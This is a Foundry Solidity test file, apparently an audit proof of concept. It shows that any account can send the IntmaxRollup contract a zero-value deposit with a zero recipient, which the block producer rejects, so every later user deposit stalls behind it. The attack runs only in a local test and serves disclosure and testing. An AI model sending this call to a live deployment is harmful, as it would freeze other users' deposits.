// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {Vm} from "forge-std/Vm.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {PinnedMleVerifierV2} from "@mle/PinnedMleVerifierV2.sol";
import {FixtureLib} from "../script/FixtureLib.sol";

/// @notice PoC for `zero-recipient-deposit-wedges-global-deposit-sequence`.
/// Attacks the unmodified `IntmaxRollup` L1 contract wired with real `PinnedMleVerifierV2`
/// adapters and `BlobKZGVerifierExt` (zero mocks).
///
/// Demonstrates that any unprivileged EOA can submit a zero-value ETH deposit with
/// `recipient == bytes32(0)`. `IntmaxRollup.deposit` accepts it, advances `depositCount`,
/// and emits `Deposited` with the exact topic0 watched by `api/lib/deposit-sequencer.js`
/// and `recipient == bytes32(0)` — the exact deposit shape that
/// `ProductionBlockProducer::produce_deposit_block` unconditionally rejects.
contract ZeroRecipientDepositWedgesGlobalDepositSequenceTest is Test {
    bytes32 private constant DEPOSITED_TOPIC0 =
        0x35cffad0c6ce159deaf160c503b69a374a9751e480083db7e6849e00f1a2c4fe;

    IntmaxRollup private rollup;

    function setUp() public {
        (, PinnedMleVerifierV2 validityAdapter) = FixtureLib.deployPinnedMleV2(FixtureLib.loadMleConfig());
        (, PinnedMleVerifierV2 withdrawalAdapter) =
            FixtureLib.deployPinnedMleV2(FixtureLib.loadWithdrawalMleConfig());
        bytes32 genesis = vm.parseJsonBytes32(FixtureLib.loadBlock(), ".genesis_state_root");
        rollup = new IntmaxRollup(
            makeAddr("fraudTreasury"),
            IPinnedMleVerifierV2(address(validityAdapter)),
            IPinnedMleVerifierV2(address(withdrawalAdapter)),
            genesis,
            0.1 ether,
            0.001 ether
        );
        rollup.setKzgVerifier(new BlobKZGVerifierExt());
    }

    function test_poc_zeroRecipientZeroValueDepositAccepted() external {
        address attacker = makeAddr("attacker");
        address alice = makeAddr("alice");
        bytes32 aliceRecipient = bytes32(uint256(0x07));

        uint64 beforeCount = rollup.depositCount();
        assertEq(IntmaxRollup.Deposited.selector, DEPOSITED_TOPIC0, "Deposited topic0 mismatch");

        vm.recordLogs();
        vm.prank(attacker);
        rollup.deposit(bytes32(0), 0, 0, bytes32(0));

        assertEq(rollup.depositCount(), beforeCount + 1, "zero-recipient deposit consumed an index");

        Vm.Log[] memory logs = vm.getRecordedLogs();
        bool found;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter == address(rollup) && logs[i].topics[0] == DEPOSITED_TOPIC0) {
                found = true;
                assertEq(uint256(logs[i].topics[1]), uint256(beforeCount), "Deposited index");
                (address depositor, bytes32 recipient, uint32 tokenIndex, uint256 amount,,) =
                    abi.decode(logs[i].data, (address, bytes32, uint32, uint256, bytes32, bytes32));
                assertEq(depositor, attacker, "attacker depositor");
                assertEq(recipient, bytes32(0), "zero recipient emitted");
                assertEq(tokenIndex, 0, "ETH tokenIndex");
                assertEq(amount, 0, "zero amount");
            }
        }
        assertTrue(found, "Deposited event emitted");

        // A legitimate user deposit afterwards receives index beforeCount + 1, strictly behind
        // the poisoned zero-recipient deposit that the block producer refuses to consume.
        vm.deal(alice, 1 ether);
        vm.prank(alice);
        rollup.deposit{value: 1 ether}(aliceRecipient, 0, 1 ether, bytes32(0));

        assertEq(rollup.depositCount(), beforeCount + 2, "legitimate deposit queued behind poisoned index");
        assertEq(rollup.totalEscrowed(), 1 ether, "legitimate deposit ETH escrowed on L1");
    }
}
